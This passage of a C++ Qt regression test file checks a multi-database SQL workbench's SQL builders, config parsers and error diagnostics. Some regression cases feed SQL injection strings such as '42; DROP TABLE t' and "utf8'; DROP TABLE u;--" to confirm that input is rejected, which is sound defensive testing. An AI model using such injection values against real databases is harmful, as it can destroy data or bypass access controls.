        QCOMPARE(sc.value(QStringLiteral("hasMore")).toBool(), true);
        QCOMPARE(sc.value(QStringLiteral("nextCursor")).toString(), QStringLiteral("qcur_v1_next"));
        QCOMPARE(sc.value(QStringLiteral("rows")).toArray().size(), 2);
    }

    // AG6: SQL Server exact routine definition lookup (prevents prefix collision)
    {
        const QString sql = quesail::sqlServerRoutineDefinitionSql(QStringLiteral("dbo"), QStringLiteral("F_GetEnumName1"));
        QVERIFY(sql.contains(QStringLiteral("sys.sql_modules")));
        QVERIFY(sql.contains(QStringLiteral("o.name = N'F_GetEnumName1'")));
        QVERIFY(!sql.contains(QStringLiteral("LIKE"), Qt::CaseInsensitive));
    }

    // AG7: DML execution feedback message formatting
    {
        quesail::QueryResult ok;
        ok.affectedRows = 4;
        ok.elapsedMs = 12;
        QCOMPARE(quesail::formatDmlExecutionMessage(QStringLiteral("update"), ok),
                 QStringLiteral("UPDATE OK, 4 row(s) affected (12 ms)"));

        quesail::QueryResult err;
        err.error = QStringLiteral("permission denied");
        err.elapsedMs = 3;
        QCOMPARE(quesail::formatDmlExecutionMessage(QStringLiteral("delete"), err),
                 QStringLiteral("DELETE failed (3 ms): permission denied"));
    }

    // AG8: SQLark JSON import with plaintext password stripping
    {
        const QByteArray payload = R"({
            "connections": [
                {"name": "prod_dm", "type": "dm", "host": "10.0.0.8", "port": 5236, "database": "ERP", "user": "SYSDBA", "password": "secret!", "group": "Core"}
            ]
        })";
        QStringList warnings;
        const auto imported = quesail::parseSqlarkConnectionsJson(payload, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.at(0).profile.driver, quesail::DatabaseKind::Dameng);
        QCOMPARE(imported.at(0).profile.port, 5236);
        QVERIFY(imported.at(0).profile.password.isEmpty());
        QVERIFY(!imported.at(0).profile.savePassword);
        QCOMPARE(imported.at(0).groupName, QStringLiteral("Core"));
        QVERIFY(!warnings.isEmpty());
    }

    // AG9: Adaptive fetch limits for multiple JSONB/LOB columns
    {
        quesail::QueryLimits base;
        base.maxRows = 1000;
        base.maxCellBytes = 64 * 1024;
        const auto safeLimits = quesail::computeAdaptiveFetchLimits(
            {QStringLiteral("INT"), QStringLiteral("JSONB"), QStringLiteral("JSONB"), QStringLiteral("JSONB")},
            base);
        QCOMPARE(safeLimits.maxRows, 100);
        QCOMPARE(safeLimits.maxCellBytes, 32 * 1024);

        const auto regularLimits = quesail::computeAdaptiveFetchLimits(
            {QStringLiteral("INT"), QStringLiteral("VARCHAR(64)")}, base);
        QCOMPARE(regularLimits.maxRows, 1000);
    }

    // AG10: Primary-screen window geometry clamping when external monitor detached
    {
        const QVector<QRect> screens{QRect(0, 0, 1440, 900)};
        const QRect offscreen(-2500, 120, 1200, 800);
        const QRect clamped = clampWindowGeometryToScreens(offscreen, screens, QSize(800, 560));
        QVERIFY(screens.at(0).contains(clamped));
        QCOMPARE(clamped.size(), QSize(1200, 800));
    }
}

void WorkbenchRegressionTest::testSprintAGBugFixesAndRegressions() {
    // Regression AG1 & AG2: Empty identifiers yield safe defaults or empty SQL
    {
        QVERIFY(quesail::sqliteRebuildCleanupSql(QStringLiteral("   ")).isEmpty());
        quesail::CatalogNode emptyNode;
        QVERIFY(quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::MySQL, emptyNode).sql.isEmpty());
    }

    // Regression AG4 & AG6: SQLite requires no password; empty routine name yields empty SQL
    {
        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.savePassword = true;
        QVERIFY(quesail::validateAgentConnectionCredentials(sqlite));
        QVERIFY(quesail::sqlServerRoutineDefinitionSql(QStringLiteral("dbo"), QStringLiteral("  ")).isEmpty());
    }

    // Regression AG7 & AG8: Cancelled execution & malformed JSON return cleanly
    {
        quesail::QueryResult cancelled;
        cancelled.cancelled = true;
        cancelled.elapsedMs = 99;
        QCOMPARE(quesail::formatDmlExecutionMessage(QString(), cancelled),
                 QStringLiteral("SQL cancelled (99 ms)"));

        QStringList warnings;
        QVERIFY(quesail::parseSqlarkConnectionsJson(QByteArray("{not-json"), &warnings).isEmpty());
        QVERIFY(!warnings.isEmpty());
    }

    // Regression AG10: Oversized saved window shrinks to screen bounds
    {
        const QVector<QRect> screens{QRect(0, 0, 1280, 720)};
        const QRect oversized(20, 20, 3000, 2000);
        const QRect clamped = clampWindowGeometryToScreens(oversized, screens, QSize(800, 560));
        QVERIFY(clamped.width() <= 1280);
        QVERIFY(clamped.height() <= 720);
        QVERIFY(screens.at(0).contains(clamped));
    }
}

void WorkbenchRegressionTest::testSprintAHFeatures() {
    // AH1: YashanDB & Oracle dialect dump transaction / DROP TABLE IF EXISTS helpers
    {
        QCOMPARE(quesail::dialectDumpStartTransactionSql(quesail::DatabaseKind::YashanDb),
                 QStringLiteral("SET TRANSACTION READ ONLY"));
        QCOMPARE(quesail::dialectDumpStartTransactionSql(quesail::DatabaseKind::MySQL),
                 QStringLiteral("START TRANSACTION"));
        QCOMPARE(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::YashanDb, QStringLiteral("\"HR\".\"USERS\"")),
                 QStringLiteral("DROP TABLE IF EXISTS \"HR\".\"USERS\";"));
        QVERIFY(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::Oracle, QStringLiteral("\"HR\".\"USERS\""))
                    .contains(QStringLiteral("EXCEPTION WHEN OTHERS THEN IF SQLCODE != -942")));
    }

    // AH2: Dameng unquoted uppercase folding vs space quoting
    {
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("abc"), false),
                 QStringLiteral("ABC"));
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("first name"), false),
                 QStringLiteral("\"first name\""));
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("abc"), true),
                 QStringLiteral("\"abc\""));
    }

    // AH3: DuckDB storage version mismatch diagnostics
    {
        const auto hint = quesail::diagnoseDuckDbVersionMismatch(
            QStringLiteral("IO Error: Trying to read a database file with version number 65, but we can only read version 64."));
        QVERIFY(hint.detected);
        QCOMPARE(hint.fileStorageVersion, QStringLiteral("65"));
        QCOMPARE(hint.supportedVersion, QStringLiteral("64"));
        QVERIFY(!hint.remediation.isEmpty());
    }

    // AH4: PostgreSQL SCRAM-SHA-256 detection & MySQL OK packet trailing NUL tolerance
    {
        QVERIFY(quesail::isPostgresScramAuthError(
            QStringLiteral("FATAL: authentication method 10 not supported (scram-sha-256)")));

        // MySQL OK packet: header=0x00, affected=2, last_id=7, status=0x0002, warnings=0x0000, info="ok" + trailing 0x00
        QByteArray okPacket;
        okPacket.append('\x00');
        okPacket.append('\x02');
        okPacket.append('\x07');
        okPacket.append('\x02');
        okPacket.append('\x00');
        okPacket.append('\x00');
        okPacket.append('\x00');
        okPacket.append("ok", 2);
        okPacket.append('\x00');

        quint64 rows = 0, lastId = 0;
        QString info;
        QVERIFY(quesail::parseMysqlOkPacketTolerant(okPacket, &rows, &lastId, &info));
        QCOMPARE(rows, static_cast<quint64>(2));
        QCOMPARE(lastId, static_cast<quint64>(7));
        QCOMPARE(info, QStringLiteral("ok"));

        // Empty info with an extra trailing 0x00 byte (cloud proxy quirk)
        QByteArray emptyInfoQuirk = QByteArray::fromHex("0000000200000000");
        QVERIFY(quesail::parseMysqlOkPacketTolerant(emptyInfoQuirk, &rows, &lastId, &info));
        QVERIFY(info.isEmpty());
    }

    // AH5: BOM / UTF-8 / UTF-16 / GB18030 text encoding detection
    {
        const QByteArray utf8Bom = QByteArray::fromHex("EFBBBF") + QByteArray("id,name\n");
        const auto d1 = quesail::detectTextEncoding(utf8Bom);
        QCOMPARE(d1.codecName, QStringLiteral("UTF-8"));
        QVERIFY(d1.hasBom);
        QCOMPARE(d1.bomLength, 3);

        const QByteArray utf16Le = QByteArray::fromHex("FFFE61006200");
        const auto d2 = quesail::detectTextEncoding(utf16Le);
        QCOMPARE(d2.codecName, QStringLiteral("UTF-16LE"));
        QVERIFY(d2.hasBom);

        // GBK/GB18030 bytes for "中文" (0xD6 0xD0 0xCE 0xC4) are invalid UTF-8
        const QByteArray gbkBytes = QByteArray::fromHex("D6D0CEC4");
        const auto d3 = quesail::detectTextEncoding(gbkBytes);
        QCOMPARE(d3.codecName, QStringLiteral("GB18030"));
        QVERIFY(!d3.hasBom);
    }

    // AH6: TDSQL-PG version recognition & PG10-safe PK query
    {
        QVERIFY(quesail::isTdsqlPgServerVersion(
            QStringLiteral("PostgreSQL 10.23 @ TBase_v5.21.10.4.2")));
        const QString pkSql = quesail::pgwirePrimaryKeyColumnsQuerySql(
            QStringLiteral("app"), QStringLiteral("orders"), true);
        QVERIFY(pkSql.contains(QStringLiteral("pg_index")));
        QVERIFY(pkSql.contains(QStringLiteral("indisprimary")));
    }

    // AH7: Unix timestamp multi-unit preview
    {
        const auto sec = quesail::formatUnixTimestampPreview(QVariant(static_cast<qint64>(1700000000)));
        QVERIFY(sec.valid);
        QCOMPARE(sec.unitLabel, QStringLiteral("seconds"));
        QVERIFY(sec.utcIso.startsWith(QStringLiteral("2023-11-14T22:13:20")));

        const auto ms = quesail::formatUnixTimestampPreview(QVariant(QStringLiteral("1700000000123")));
        QVERIFY(ms.valid);
        QCOMPARE(ms.unitLabel, QStringLiteral("milliseconds"));

        const auto us = quesail::formatUnixTimestampPreview(QVariant(static_cast<qint64>(1700000000123456LL)));
        QVERIFY(us.valid);
        QCOMPARE(us.unitLabel, QStringLiteral("microseconds"));
    }

    // AH8: Concurrent read-only query session policy
    {
        quesail::ConnectionProfile clickhouse;
        clickhouse.driver = quesail::DatabaseKind::ClickHouse;
        clickhouse.advanced.maxSessions = 6;
        QVERIFY(quesail::allowsConcurrentReadOnlyQueries(clickhouse, 2));
        QVERIFY(!quesail::allowsConcurrentReadOnlyQueries(clickhouse, 6));

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QVERIFY(!quesail::allowsConcurrentReadOnlyQueries(sqlite, 0));
    }

    // AH9: Athena Managed Query Results vs S3 output path validation
    {
        quesail::AthenaQueryResultsConfig managed;
        managed.managedQueryResults = true;
        managed.workgroup = QStringLiteral("analytics_wg");
        QVERIFY(quesail::validateAthenaQueryResultsConfig(managed));

        quesail::AthenaQueryResultsConfig unmanaged;
        unmanaged.managedQueryResults = false;
        unmanaged.s3OutputLocation = QStringLiteral("s3://my-athena-bucket/results/");
        QVERIFY(quesail::validateAthenaQueryResultsConfig(unmanaged));
    }

    // AH10: Bounded editor & ANSI-stripped terminal context for AI assistant
    {
        const QString term = QStringLiteral("\x1B[31mError line 1\x1B[0m\nFinal status line");
        const auto ctx = quesail::buildBoundedEditorAssistantContext(
            QStringLiteral("SELECT * FROM users;"),
            QStringLiteral("users"),
            QStringLiteral("app_db"),
            QStringLiteral("public"),
            term,
            256,
            256);
        QVERIFY(!ctx.truncated);
        QVERIFY(!ctx.terminalExcerpt.contains(QStringLiteral("\x1B")));
        QVERIFY(ctx.terminalExcerpt.contains(QStringLiteral("Final status line")));
    }
}

void WorkbenchRegressionTest::testSprintAHBugFixesAndRegressions() {
    // Regression AH1, AH2, AH3: Empty inputs / non-matching errors behave cleanly
    {
        QVERIFY(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::MySQL, QStringLiteral("  ")).isEmpty());
        QVERIFY(quesail::formatIdentifierWithQuotingPolicy(quesail::DatabaseKind::Dameng, QString(), false).isEmpty());
        QVERIFY(!quesail::diagnoseDuckDbVersionMismatch(QStringLiteral("Connection refused")).detected);
        QVERIFY(!quesail::isPostgresScramAuthError(QStringLiteral("password authentication failed")));
    }

    // Regression AH4: ERR packet (0xFF) or truncated MySQL packet returns false
    {
        QByteArray errPacket = QByteArray::fromHex("FF1504");
        QVERIFY(!quesail::parseMysqlOkPacketTolerant(errPacket));
        QVERIFY(!quesail::parseMysqlOkPacketTolerant(QByteArray::fromHex("000102")));
    }

    // Regression AH7: Tiny integer IDs are not misclassified as 1970 timestamps
    {
        QVERIFY(!quesail::formatUnixTimestampPreview(QVariant(42)).valid);
        QVERIFY(!quesail::formatUnixTimestampPreview(QVariant(QStringLiteral("not-a-number"))).valid);
    }

    // Regression AH9 & AH10: Athena without S3/managed fails with reason; long SQL truncates cleanly
    {
        quesail::AthenaQueryResultsConfig bad;
        bad.managedQueryResults = false;
        bad.s3OutputLocation = QStringLiteral("http://not-s3/bucket");
        QString reason;
        QVERIFY(!quesail::validateAthenaQueryResultsConfig(bad, &reason));
        QVERIFY(!reason.isEmpty());

        const auto big = quesail::buildBoundedEditorAssistantContext(
            QString(1000, QLatin1Char('A')), QString(), QStringLiteral("d"), QStringLiteral("s"),
            QStringLiteral("HEAD_") + QString(1000, QLatin1Char('T')), 256, 256);
        QVERIFY(big.truncated);
        QCOMPARE(big.activeSql.size(), 256);
        QCOMPARE(big.terminalExcerpt.size(), 256);
        QVERIFY(!big.terminalExcerpt.contains(QStringLiteral("HEAD_")));
    }
}

void WorkbenchRegressionTest::testSprintAIFeatures() {
    // AI1: SQL Server DATETIME millisecond-rounding safe key predicate
    {
        QCOMPARE(quesail::formatSqlServerDateTimeKeyPredicate(
                     QStringLiteral("[created_at]"),
                     QStringLiteral("2026-12-14T07:45:00.123"),
                     QStringLiteral("DATETIME")),
                 QStringLiteral("[created_at] = CAST('2026-12-14T07:45:00.123' AS DATETIME)"));
        QCOMPARE(quesail::formatSqlServerDateTimeKeyPredicate(
                     QStringLiteral("[updated_at]"),
                     QStringLiteral("2026-12-14T07:45:00.1234567"),
                     QStringLiteral("DATETIME2(7)")),
                 QStringLiteral("[updated_at] = CAST('2026-12-14T07:45:00.1234567' AS DATETIME2)"));
    }

    // AI2: PostgreSQL sequence setval SQL with explicit is_called
    {
        QCOMPARE(quesail::buildPostgresSequenceSetValueSql(
                     QStringLiteral("billing"), QStringLiteral("invoice_seq"), 5, true),
                 QStringLiteral("SELECT setval('\"billing\".\"invoice_seq\"', 5, true);"));
        QCOMPARE(quesail::buildPostgresSequenceSetValueSql(
                     QString(), QStringLiteral("seq1"), 1, false),
                 QStringLiteral("SELECT setval('\"public\".\"seq1\"', 1, false);"));
    }

    // AI3: OpenSSH ~/.ssh/config parser (ignores wildcards, expands ~/ identity path)
    {
        const QString cfg = QStringLiteral(
            "# comment\n"
            "Host prod-db\n"
            "  HostName 10.20.30.40\n"
            "  User ops\n"
            "  Port 2222\n"
            "  IdentityFile ~/.ssh/id_ed25519\n"
            "  ProxyJump bastion\n"
            "Host *\n"
            "  ServerAliveInterval 60\n");
        const auto entries = quesail::parseOpenSshConfigText(cfg);
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).alias, QStringLiteral("prod-db"));
        QCOMPARE(entries.at(0).hostName, QStringLiteral("10.20.30.40"));
        QCOMPARE(entries.at(0).user, QStringLiteral("ops"));
        QCOMPARE(entries.at(0).port, 2222);
        QCOMPARE(entries.at(0).proxyJump, QStringLiteral("bastion"));
        QVERIFY(!entries.at(0).identityFile.startsWith(QLatin1Char('~')));
    }

    // AI4: Custom SSH agent socket (1Password / custom socket) & env fallback
    {
        const QString onePassword = quesail::resolveSshAgentSocketPath(
            QStringLiteral("~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock"),
            QStringLiteral("/tmp/ssh-fallback.sock"));
        QVERIFY(!onePassword.startsWith(QLatin1Char('~')));
        QVERIFY(onePassword.endsWith(QStringLiteral("/agent.sock")));

        QCOMPARE(quesail::resolveSshAgentSocketPath(QString(), QStringLiteral("/tmp/ssh-fallback.sock")),
                 QStringLiteral("/tmp/ssh-fallback.sock"));
    }

    // AI5: macOS Local Network block, TLS PKIX trust & Oracle unclean shutdown diagnostics
    {
        QVERIFY(quesail::isMacOsLocalNetworkBlockedError(
            QStringLiteral("connect failed: No route to host (errno 65)")));
        QVERIFY(quesail::isTlsCertificateTrustError(
            QStringLiteral("SQL Error [HY000]: PKIX path building failed: SunCertPathBuilderException")));
        QVERIFY(quesail::isOracleUncleanShutdownError(
            QStringLiteral("OracleSQLError(code: uncleanShutdown) ORA-03113 end-of-file on communication channel")));
    }

    // AI6: AWS RDS IAM target validation with automatic hostname region inference
    {
        const auto ok = quesail::validateAwsRdsIamTarget(
            QStringLiteral("mydb.cluster-xyz123.ap-southeast-1.rds.amazonaws.com"),
            5432,
            QStringLiteral("iam_reader"));
        QVERIFY(ok.valid);
        QCOMPARE(ok.inferredRegion, QStringLiteral("ap-southeast-1"));
    }

    // AI7: Dump executable path validator (distinguishes executable vs non-executable / missing)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString binPath = dir.filePath(QStringLiteral("pg_dump_mock"));
        QFile f(binPath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("#!/bin/sh\necho ok\n");
        f.close();
        QVERIFY(f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner));

        const auto goodCheck = quesail::validateDumpExecutablePath(binPath);
        QVERIFY(goodCheck.executable);
        QVERIFY(!goodCheck.resolvedPath.isEmpty());
    }

    // AI8: HTTP tunnel stateless CGI session mode check
    {
        QVERIFY(quesail::evaluateHttpTunnelSessionMode(true, false).statelessCompatible);
        const auto txCheck = quesail::evaluateHttpTunnelSessionMode(false, true);
        QVERIFY(!txCheck.statelessCompatible);
        QVERIFY(!txCheck.warning.isEmpty());
    }

    // AI9: Stale tab connection rebinding after cold restart (ID fallback to case-insensitive name)
    {
        quesail::ConnectionProfile p;
        p.id = QStringLiteral("new-uuid-42");
        p.name = QStringLiteral("Production DB2");
        QCOMPARE(quesail::resolveRestoredTabConnectionId(
                     QStringLiteral("stale-uuid-1"), QStringLiteral("production db2"), {p}),
                 QStringLiteral("new-uuid-42"));
    }

    // AI10: Read-only query result editability reason diagnostic
    {
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(true, true, false, false).isEmpty());
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(false, false, false, false)
                    .contains(QStringLiteral("single base table")));
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(true, false, false, false)
                    .contains(QStringLiteral("primary key")));
    }
}

void WorkbenchRegressionTest::testSprintAIBugFixesAndRegressions() {
    // Regression AI1 & AI2: Empty identifiers yield empty SQL safely
    {
        QVERIFY(quesail::formatSqlServerDateTimeKeyPredicate(QString(), QStringLiteral("2026-01-01")).isEmpty());
        QVERIFY(quesail::buildPostgresSequenceSetValueSql(QStringLiteral("public"), QStringLiteral("   "), 1).isEmpty());
    }

    // Regression AI3 & AI4: Port out of range keeps default 22; control chars rejected
    {
        const auto entries = quesail::parseOpenSshConfigText(QStringLiteral("Host badport\n  Port 99999\n"));
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).port, 22);
        QVERIFY(quesail::resolveSshAgentSocketPath(QStringLiteral("/tmp/sock\n"), QString()).isEmpty());
    }

    // Regression AI5 & AI6: Non-matching errors stay false; custom host without region fails clearly
    {
        QVERIFY(!quesail::isMacOsLocalNetworkBlockedError(QStringLiteral("Access denied for user")));
        QVERIFY(!quesail::isTlsCertificateTrustError(QStringLiteral("Access denied for user")));
        QVERIFY(!quesail::isOracleUncleanShutdownError(QStringLiteral("ORA-00942 table does not exist")));

        const auto missingRegion = quesail::validateAwsRdsIamTarget(
            QStringLiteral("rds.internal.corp"), 5432, QStringLiteral("iam_user"), QString());
        QVERIFY(!missingRegion.valid);
        QVERIFY(!missingRegion.error.isEmpty());
    }

    // Regression AI7 & AI9: Missing dump binary fails cleanly; unknown saved tab yields empty id
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const auto missingCheck = quesail::validateDumpExecutablePath(dir.filePath(QStringLiteral("missing_pg_dump")));
        QVERIFY(!missingCheck.executable);
        QVERIFY(!missingCheck.error.isEmpty());

        const auto dirCheck = quesail::validateDumpExecutablePath(dir.path());
        QVERIFY(!dirCheck.executable);

        QVERIFY(quesail::resolveRestoredTabConnectionId(
                    QStringLiteral("old-id"), QStringLiteral("missing"), {}).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAJFeatures() {
    // AJ1: DDL qualification modes (Unqualified, SchemaOnly, Full)
    {
        quesail::CatalogNode node;
        node.database = QStringLiteral("erp_db");
        node.schema = QStringLiteral("sales");
        node.object = QStringLiteral("orders");
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::Unqualified),
                 QStringLiteral("\"orders\""));
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::SchemaOnly),
                 QStringLiteral("\"sales\".\"orders\""));
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::Full),
                 QStringLiteral("\"erp_db\".\"sales\".\"orders\""));
    }

    // AJ2: Functional / expression index key item formatting
    {
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::MySQL, QStringLiteral("lower(email)")),
                 QStringLiteral("(lower(email))"));
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::PostgreSQL, QStringLiteral("created_at desc")),
                 QStringLiteral("\"created_at\" DESC"));
    }

    // AJ3: Bounded header column width considering long column descriptions
    {
        const int narrowWithLongComment = quesail::ui::computeBoundedHeaderColumnWidth(50, 900, 60, true, 64, 320);
        QCOMPARE(narrowWithLongComment, 180);
        const int wideData = quesail::ui::computeBoundedHeaderColumnWidth(50, 900, 260, true, 64, 320);
        QCOMPARE(wideData, 260);
    }

    // AJ4: Dialect safe query cancellation SQL builder
    {
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::MySQL, QStringLiteral("4215"), true),
                 QStringLiteral("KILL QUERY 4215"));
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("9821"), true),
                 QStringLiteral("SELECT pg_cancel_backend(9821)"));
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::Oracle, QStringLiteral("105, 42"), true),
                 QStringLiteral("ALTER SYSTEM CANCEL SQL '105,42'"));
    }

    // AJ5: Export timeout & empty-output guard
    {
        const auto timeoutChk = quesail::evaluateExportCompletion(true, QString(), 0);
        QVERIFY(!timeoutChk.ok);
        QVERIFY(timeoutChk.shouldDeletePartialFile);

        const auto emptyChk = quesail::evaluateExportCompletion(false, QString(), 0, true);
        QVERIFY(!emptyChk.ok);
        QVERIFY(emptyChk.shouldDeletePartialFile);

        const auto okChk = quesail::evaluateExportCompletion(false, QString(), 2048, true);
        QVERIFY(okChk.ok);
        QVERIFY(!okChk.shouldDeletePartialFile);
    }

    // AJ6: Native CLI missing shared library error diagnosis
    {
        const QString diag = quesail::diagnoseCliSharedLibraryError(
            QStringLiteral("/usr/bin/mysql: error while loading shared libraries: libedit.so.0: cannot open shared object file"));
        QVERIFY(diag.contains(QStringLiteral("libedit.so.0")));
    }

    // AJ7: Client encoding init SQL builder
    {
        QCOMPARE(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("WIN1252")),
                 QStringLiteral("SET client_encoding TO 'WIN1252'"));
        QCOMPARE(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::MySQL, QStringLiteral("utf8mb4")),
                 QStringLiteral("SET NAMES 'utf8mb4'"));
    }

    // AJ8: ClickHouse Nested(...) flattened column expander
    {
        const auto cols = quesail::expandClickHouseNestedColumn(
            QStringLiteral("events"),
            QStringLiteral("Nested(id UInt64, price Decimal(10, 2), tags Map(String, String))"));
        QCOMPARE(cols.size(), 3);
        QCOMPARE(cols.at(0).fullName, QStringLiteral("events.id"));
        QCOMPARE(cols.at(0).arrayType, QStringLiteral("Array(UInt64)"));
        QCOMPARE(cols.at(1).arrayType, QStringLiteral("Array(Decimal(10, 2))"));
        QCOMPARE(cols.at(2).arrayType, QStringLiteral("Array(Map(String, String))"));
    }

    // AJ9: Millisecond epoch UTC formatting
    {
        QCOMPARE(quesail::formatEpochMillisUtc(1700000000123LL),
                 QStringLiteral("2023-11-14T22:13:20.123Z"));
    }

    // AJ10: Unbounded join performance risk preflight check
    {
        const auto risky = quesail::inspectSelectPerformanceRisk(
            QStringLiteral("SELECT * FROM a JOIN b ON a.id = b.aid"));
        QVERIFY(risky.hasRisk);
        QCOMPARE(risky.code, QStringLiteral("UNBOUNDED_JOIN"));

        const auto safe = quesail::inspectSelectPerformanceRisk(
            QStringLiteral("SELECT * FROM a JOIN b ON a.id = b.aid WHERE a.tenant_id = 7 LIMIT 100"));
        QVERIFY(!safe.hasRisk);
    }
}

void WorkbenchRegressionTest::testSprintAJBugFixesAndRegressions() {
    // Regression AJ1 & AJ4: Empty object / non-numeric injection session IDs return empty safely
    {
        quesail::CatalogNode emptyNode;
        QVERIFY(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, emptyNode).isEmpty());
        QVERIFY(quesail::buildCancelQuerySql(quesail::DatabaseKind::MySQL, QStringLiteral("42; DROP TABLE t")).isEmpty());
        QVERIFY(quesail::buildCancelQuerySql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("1 or 1=1")).isEmpty());
    }

    // Regression AJ6 & AJ7: Safe non-matching stderr & invalid encoding chars return empty
    {
        QVERIFY(quesail::diagnoseCliSharedLibraryError(QStringLiteral("normal dump completed")).isEmpty());
        QVERIFY(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("utf8'; DROP TABLE u;--")).isEmpty());
    }

    // Regression AJ8 & AJ10: Non-Nested ClickHouse types & DML statements stay benign
    {
        QVERIFY(quesail::expandClickHouseNestedColumn(QStringLiteral("arr"), QStringLiteral("Array(String)")).isEmpty());
        QVERIFY(!quesail::inspectSelectPerformanceRisk(QStringLiteral("UPDATE t SET a = 1")).hasRisk);
    }
}

void WorkbenchRegressionTest::testSprintAKFeatures() {
    // AK1: PostgreSQL pg_service.conf parser (excludes password field)
    {
        const QString ini = QStringLiteral(
            "# shared service config\n"
            "[prod_rw]\n"
            "host=pg.internal.net\n"
            "port=5433\n"
            "dbname=billing\n"
            "user=reporter\n"
            "password=ignoreme\n"
            "sslmode=verify-full\n"
            "sslnegotiation=direct\n");
        const auto entries = quesail::parsePgServiceConfigText(ini);
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).serviceName, QStringLiteral("prod_rw"));
        QCOMPARE(entries.at(0).host, QStringLiteral("pg.internal.net"));
        QCOMPARE(entries.at(0).port, 5433);
        QCOMPARE(entries.at(0).dbname, QStringLiteral("billing"));
        QCOMPARE(entries.at(0).user, QStringLiteral("reporter"));
        QCOMPARE(entries.at(0).sslMode, QStringLiteral("verify-full"));
        QCOMPARE(entries.at(0).sslNegotiation, QStringLiteral("direct"));
    }

    // AK2: PG 17+ direct SSL negotiation parameter
    {
        QCOMPARE(quesail::formatPostgresSslNegotiationOption(true, 17),
                 QStringLiteral("sslnegotiation=direct"));
        QCOMPARE(quesail::formatPostgresSslNegotiationOption(true, 16),
                 QStringLiteral("sslnegotiation=postgres"));
    }

    // AK3: Persistent per-table filter history with deduplication
    {
        const QString testKey = QStringLiteral("sprint_ak_test/public.orders");
        const auto cleanup = qScopeGuard([&] { quesail::ui::clearTableFilterHistory(testKey); });
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("status = 'open'"), 5);
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("total > 100"), 5);
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("status = 'open'"), 5);
        const QStringList history = quesail::ui::loadTableFilterHistory(testKey);
        QCOMPARE(history.size(), 2);
        QCOMPARE(history.at(0), QStringLiteral("status = 'open'"));
        QCOMPARE(history.at(1), QStringLiteral("total > 100"));
    }

    // AK4: Typed composite FK jump predicate (UUID cast + partition key)
    {
        const QString whereSql = quesail::buildTypedCompositeFkJumpFilterSql(
            {QStringLiteral("tenant_id"), QStringLiteral("region_day")},
            {QStringLiteral("uuid"), QStringLiteral("integer")},
            {QStringLiteral("550e8400-e29b-41d4-a716-446655440000"), 20261214},
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(whereSql,
                 QStringLiteral("\"tenant_id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid AND \"region_day\" = 20261214"));
    }

    // AK5: Partitioned big-table preview query with filter and limit
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("analytics");
        node.object = QStringLiteral("events_p2026");
        QCOMPARE(quesail::buildPartitionedTablePreviewSql(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("tenant_id = 9;"), 50),
                 QStringLiteral("SELECT * FROM \"analytics\".\"events_p2026\" WHERE tenant_id = 9 LIMIT 50"));
        QCOMPARE(quesail::buildPartitionedTablePreviewSql(
                     quesail::DatabaseKind::SQLServer, node, QStringLiteral("tenant_id = 9"), 50),
                 QStringLiteral("SELECT TOP 50 * FROM [analytics].[events_p2026] WHERE tenant_id = 9"));
    }

    // AK6: Iterative bounded WKT geometry nesting depth validator
    {
        const auto ok = quesail::inspectWktGeometryComplexity(
            QStringLiteral("POLYGON((0 0, 10 0, 10 10, 0 10, 0 0))"), 16, 50000);
        QVERIFY(ok.safe);
        QCOMPARE(ok.maxDepth, 2);
        QCOMPARE(ok.coordinatePairs, 5);
    }

    // AK7: Bidirectional table relations summary
    {
        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject oFk;
        oFk.kind = quesail::TableObjectKind::ForeignKey;
